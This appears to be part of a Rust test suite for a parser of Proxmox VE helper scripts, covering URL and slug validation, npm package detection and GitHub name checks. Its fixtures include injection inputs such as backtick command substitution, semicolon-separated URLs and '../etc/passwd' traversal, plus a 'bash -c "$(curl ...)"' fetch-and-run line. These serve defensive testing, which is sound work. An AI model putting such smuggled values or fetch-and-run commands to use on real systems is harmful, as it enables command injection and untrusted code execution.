            r#""https://raw.githubusercontent.com/community-scripts/ProxmoxVE/${BRANCH}""#,
            r#""https://a.example/`id`""#,
            "https://a.example/x;y",
            r#""https://a.example/x" extra"#,
        ] {
            let content = format!(
                "export COMMUNITY_SCRIPTS_URL={value}\nexport UPDATE_SCRIPT_NAME=\"paperless-ngx\"\n"
            );
            assert!(
                parse_phs_scripts(&content).is_empty(),
                "value {value} must be rejected"
            );
        }
    }

    #[test]
    fn parse_new_format_invalid_slug_rejected() {
        let content = NEW_FORMAT_UPDATE_SCRIPT.replace(
            r#"export UPDATE_SCRIPT_NAME="paperless-ngx""#,
            r#"export UPDATE_SCRIPT_NAME="../etc/passwd""#,
        );
        assert!(parse_phs_scripts(&content).is_empty());
    }

    #[test]
    fn parse_new_format_scripts_root_base_matches() {
        // Base derivation must include scripts_root: the PVEHS source lives
        // under scripts/pvehs.
        let content = "export COMMUNITY_SCRIPTS_URL=\"https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs\"\nexport UPDATE_SCRIPT_NAME=\"uptrakit-agent\"\n";
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(
            scripts[0].script_url,
            "https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs/ct/uptrakit-agent.sh"
        );
    }

    #[test]
    fn parse_new_format_bare_owner_repo_branch_base_rejected_for_scripts_root_source() {
        // Guard against hand-composed base forms: if the forms were built
        // from owner/repo/branch alone (without scripts_root), this WOULD
        // match. It must not.
        let content = "export COMMUNITY_SCRIPTS_URL=\"https://raw.githubusercontent.com/worried-networking/uptrakit/main\"\nexport UPDATE_SCRIPT_NAME=\"uptrakit-agent\"\n";
        assert!(parse_phs_scripts(content).is_empty());
    }

    #[test]
    fn literal_scan_wins_over_export_pass() {
        // Mixed content: a literal CT URL is present, so the export pass
        // never runs and the literal result stands alone.
        let content = format!(
            "{NEW_FORMAT_UPDATE_SCRIPT}\nbash -c \"$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/sonarr.sh)\"\n"
        );
        let scripts = parse_phs_scripts(&content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "sonarr");
    }

    #[test]
    fn base_forms_derive_from_prefix_builders() {
        let source = SOURCES
            .iter()
            .find(|s| !s.scripts_root.is_empty())
            .expect("a scripts_root source exists in SOURCES");
        let forms = source.base_forms();
        assert_eq!(
            forms[0],
            "https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs"
        );
        assert_eq!(
            forms[1],
            "https://github.com/worried-networking/uptrakit/raw/main/scripts/pvehs"
        );
    }

    #[test]
    fn every_source_base_form_survives_export_extraction() {
        // Guard against future SOURCES edits: `extract_export_literal` rejects
        // values containing any SHELL_METACHARACTERS char (e.g. `~ # = { }`).
        // A base form carrying one would silently never match a new-format
        // file. Assert every canonical base round-trips through the extractor.
        // (Current bases hold only `: / . -`, none of which are rejected.)
        for source in SOURCES {
            for form in source.base_forms() {
                let content = format!(
                    "export COMMUNITY_SCRIPTS_URL=\"{form}\"\nexport UPDATE_SCRIPT_NAME=\"x\"\n"
                );
                assert_eq!(
                    extract_export_literal(&content, "COMMUNITY_SCRIPTS_URL").as_deref(),
                    Some(form.as_str()),
                    "SOURCES base form {form} must survive export extraction; a metacharacter in a base silently breaks new-format matching"
                );
            }
        }
    }

    // ── slug_to_display_name ────────────────────────────────────────

    #[test]
    fn display_name_single_word() {
        assert_eq!(slug_to_display_name("booklore"), "Booklore");
    }

    #[test]
    fn display_name_hyphenated() {
        assert_eq!(
            slug_to_display_name("crafty-controller"),
            "Crafty Controller"
        );
    }

    #[test]
    fn display_name_with_digits() {
        assert_eq!(slug_to_display_name("app2go"), "App2go");
    }

    #[test]
    fn display_name_empty() {
        assert_eq!(slug_to_display_name(""), "");
    }

    #[test]
    fn display_name_single_char() {
        assert_eq!(slug_to_display_name("a"), "A");
    }

    // ── parse_version_file ──────────────────────────────────────────

    #[test]
    fn version_file_simple() {
        assert_eq!(parse_version_file("1.18.5"), Some("1.18.5"));
    }

    #[test]
    fn version_file_with_newline() {
        assert_eq!(parse_version_file("1.18.5\n"), Some("1.18.5"));
    }

    #[test]
    fn version_file_with_whitespace() {
        assert_eq!(parse_version_file("  1.18.5  \n"), Some("1.18.5"));
    }

    #[test]
    fn version_file_empty() {
        assert_eq!(parse_version_file(""), None);
    }

    #[test]
    fn version_file_whitespace_only() {
        assert_eq!(parse_version_file("   \n  "), None);
    }

    #[test]
    fn version_file_non_semver() {
        assert_eq!(parse_version_file("v2.0-beta"), Some("v2.0-beta"));
    }

    // ── validate_package_identifier ─────────────────────────────────

    #[test]
    fn valid_identifier_simple() {
        assert!(validate_package_identifier("booklore").is_ok());
    }

    #[test]
    fn valid_identifier_with_hyphens() {
        assert!(validate_package_identifier("crafty-controller").is_ok());
    }

    #[test]
    fn valid_identifier_with_digits() {
        assert!(validate_package_identifier("app2go").is_ok());
    }

    #[test]
    fn invalid_identifier_empty() {
        assert!(validate_package_identifier("").is_err());
    }

    #[test]
    fn invalid_identifier_uppercase() {
        assert!(validate_package_identifier("BookLore").is_err());
    }

    #[test]
    fn invalid_identifier_spaces() {
        assert!(validate_package_identifier("crafty controller").is_err());
    }

    #[test]
    fn invalid_identifier_path_traversal() {
        assert!(validate_package_identifier("../etc/passwd").is_err());
    }

    #[test]
    fn invalid_identifier_leading_dash() {
        assert!(validate_package_identifier("-leading").is_err());
    }

    #[test]
    fn valid_identifier_numeric_start() {
        assert!(validate_package_identifier("2fauth").is_ok());
    }

    // ── is_valid_slug ───────────────────────────────────────────────

    #[test]
    fn slug_valid() {
        assert!(is_valid_slug("booklore"));
        assert!(is_valid_slug("crafty-controller"));
        assert!(is_valid_slug("app2go"));
    }

    #[test]
    fn slug_invalid() {
        assert!(!is_valid_slug(""));
        assert!(!is_valid_slug("-leading"));
        assert!(!is_valid_slug("UPPER"));
        assert!(!is_valid_slug("has space"));
        assert!(!is_valid_slug("path/traversal"));
    }

    // ── parse_npm_install_global_line ───────────────────────────────

    #[test]
    fn npm_install_g_plain() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g n8n"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_global_long_flag() {
        assert_eq!(
            parse_npm_install_global_line("npm install --global n8n"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_i_g_abbreviation() {
        assert_eq!(
            parse_npm_install_global_line("npm i -g n8n"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_g_with_version_suffix() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g n8n@1.2.3"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_g_with_latest_suffix() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g n8n@latest"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_g_with_var_suffix() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g n8n@${N8N_VERSION}"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_g_scoped_package() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g @angular/cli"),
            Some("@angular/cli".to_string())
        );
    }

    #[test]
    fn npm_install_g_scoped_with_version() {
        assert_eq!(
            parse_npm_install_global_line("npm install -g @angular/cli@17.0.0"),
            Some("@angular/cli".to_string())
        );
    }

    #[test]
    fn npm_install_g_with_std_prefix() {
        // Common PHS prefix $STD
        assert_eq!(
            parse_npm_install_global_line("$STD npm install -g n8n"),
            Some("n8n".to_string())
        );
    }

    #[test]
    fn npm_install_no_global_flag_returns_none() {
        assert_eq!(parse_npm_install_global_line("npm install n8n"), None);
    }

    #[test]
    fn apt_install_line_returns_none() {
        assert_eq!(parse_npm_install_global_line("apt install -y nodejs"), None);
    }

    #[test]
    fn empty_line_returns_none() {
        assert_eq!(parse_npm_install_global_line(""), None);
    }

    // ── extract_npm_package ─────────────────────────────────────────

    #[test]
    fn extract_npm_package_simple() {
        let content = "npm install -g n8n\n";
        assert_eq!(extract_npm_package(content), Some("n8n".to_string()));
    }

    #[test]
    fn extract_npm_package_filters_system_packages() {
        // npm itself is a system package and must be filtered.
        let content = "npm install -g npm\n";
        assert_eq!(extract_npm_package(content), None);
    }

    #[test]
    fn extract_npm_package_filters_yarn() {
        let content = "npm install -g yarn\n";
        assert_eq!(extract_npm_package(content), None);
    }

    #[test]
    fn extract_npm_package_first_non_system_wins() {
        let content = "npm install -g npm\nnpm install -g n8n\n";
        assert_eq!(extract_npm_package(content), Some("n8n".to_string()));
    }

    #[test]
    fn extract_npm_package_no_match_returns_none() {
        let content = "apt install -y nodejs\n";
        assert_eq!(extract_npm_package(content), None);
    }

    // ── analyze_phs_script with npm ─────────────────────────────────

    #[test]
    fn analyze_n8n_npm_detected() {
        let content = r#"
APP="n8n"
apt-get install -y curl wget gnupg build-essential nodejs npm git
npm install -g n8n
"#;
        let result = analyze_phs_script("n8n", content);
        assert!(result.github_owner.is_none());
        assert!(result.github_repo.is_none());
        assert_eq!(result.npm_package.as_deref(), Some("n8n"));
        assert!(result.apt_package.is_none());
        assert_eq!(result.app_name.as_deref(), Some("n8n"));
    }

    #[test]
    fn analyze_npm_with_version_suffix() {
        let content = "npm install -g n8n@${N8N_VERSION}\n";
        let result = analyze_phs_script("n8n", content);
        assert_eq!(result.npm_package.as_deref(), Some("n8n"));
    }

    #[test]
    fn analyze_github_preferred_over_npm() {
        // GitHub detection wins over npm.
        let content = r#"
check_for_gh_release "myapp" "myorg/myapp"
npm install -g myapp
"#;
        let result = analyze_phs_script("myapp", content);
        assert_eq!(result.github_owner.as_deref(), Some("myorg"));
        assert!(result.npm_package.is_none());
    }

    #[test]
    fn analyze_npm_preferred_over_apt() {
        // npm detection wins over APT.
        let content = r#"
npm install -g n8n
apt install -y somepackage
"#;
        let result = analyze_phs_script("n8n", content);
        assert_eq!(result.npm_package.as_deref(), Some("n8n"));
        assert!(result.apt_package.is_none());
    }

    #[test]
    fn analyze_npm_system_package_falls_through_to_apt() {
        // Only system npm package → should fall through to APT.
        let content = r#"
npm install -g npm
apt install -y grafana
"#;
        let result = analyze_phs_script("grafana", content);
        assert!(result.npm_package.is_none());
        assert_eq!(result.apt_package.as_deref(), Some("grafana"));
    }

    // ── extract_npm_package from install scripts ─────────────────────
    // These tests document the install-script fallback scenario (e.g. n8n):
    // the CT script has no npm/GitHub/APT line directly, but the install script
    // contains `npm install -g <pkg>`.  The fallback path in plugin.rs calls
    // extract_npm_package on the install script body before trying APT candidates.

    #[test]
    fn extract_npm_from_install_script_n8n_style() {
        // Simulates an n8n-install.sh: apt installs only system deps, then npm.
        let content = r#"
apt-get install -y curl wget gnupg build-essential nodejs npm git
$STD npm install -g n8n@latest
"#;
        assert_eq!(extract_npm_package(content), Some("n8n".to_string()));
    }

    #[test]
    fn extract_npm_from_install_script_only_system_apt() {
        // Install script has no npm global install → returns None.
        let content = r#"
apt-get install -y curl wget gnupg build-essential nodejs npm git
apt-get upgrade -y
"#;
        assert_eq!(extract_npm_package(content), None);
    }

    #[test]
    fn extract_npm_preferred_over_apt_candidates_in_install_script() {
        // When an install script has both npm install -g and apt install of a
        // non-system package, npm takes priority (matches plugin.rs fallback order).
        let content = r#"
apt-get install -y curl wget
apt-get install -y somepackage
npm install -g n8n
"#;
        // extract_npm_package returns the npm package.
        assert_eq!(extract_npm_package(content), Some("n8n".to_string()));
        // extract_apt_package_candidates also finds somepackage, but plugin.rs
        // checks npm first, so it would emit an npm target, not APT.
        let candidates = extract_apt_package_candidates(content);
        assert!(candidates.contains(&"somepackage".to_string()));
    }

    // ── is_valid_gh_component ───────────────────────────────────────

    #[test]
    fn gh_component_accepts_valid_names() {
        assert!(is_valid_gh_component("owner"));
        assert!(is_valid_gh_component("my-repo"));
        assert!(is_valid_gh_component("My_Repo.v2"));
        assert!(is_valid_gh_component("a"));
        assert!(is_valid_gh_component("123"));
    }

    #[test]
    fn gh_component_rejects_empty() {
        assert!(!is_valid_gh_component(""));
    }

    #[test]
    fn gh_component_rejects_slash() {
        assert!(!is_valid_gh_component("owner/repo"));
    }

    #[test]
    fn gh_component_rejects_path_traversal() {
        assert!(!is_valid_gh_component(".."));
        assert!(!is_valid_gh_component("a..b"));
    }

    #[test]
    fn gh_component_rejects_special_characters() {
        assert!(!is_valid_gh_component("owner@repo"));
        assert!(!is_valid_gh_component("owner%repo"));
        assert!(!is_valid_gh_component("owner#repo"));
        assert!(!is_valid_gh_component("owner repo"));
        assert!(!is_valid_gh_component("owner\trepo"));
    }

    #[test]
    fn gh_component_rejects_overly_long_names() {
        let long_name = "a".repeat(101);
        assert!(!is_valid_gh_component(&long_name));
        // At limit is fine
        let at_limit = "a".repeat(100);
        assert!(is_valid_gh_component(&at_limit));
    }
}
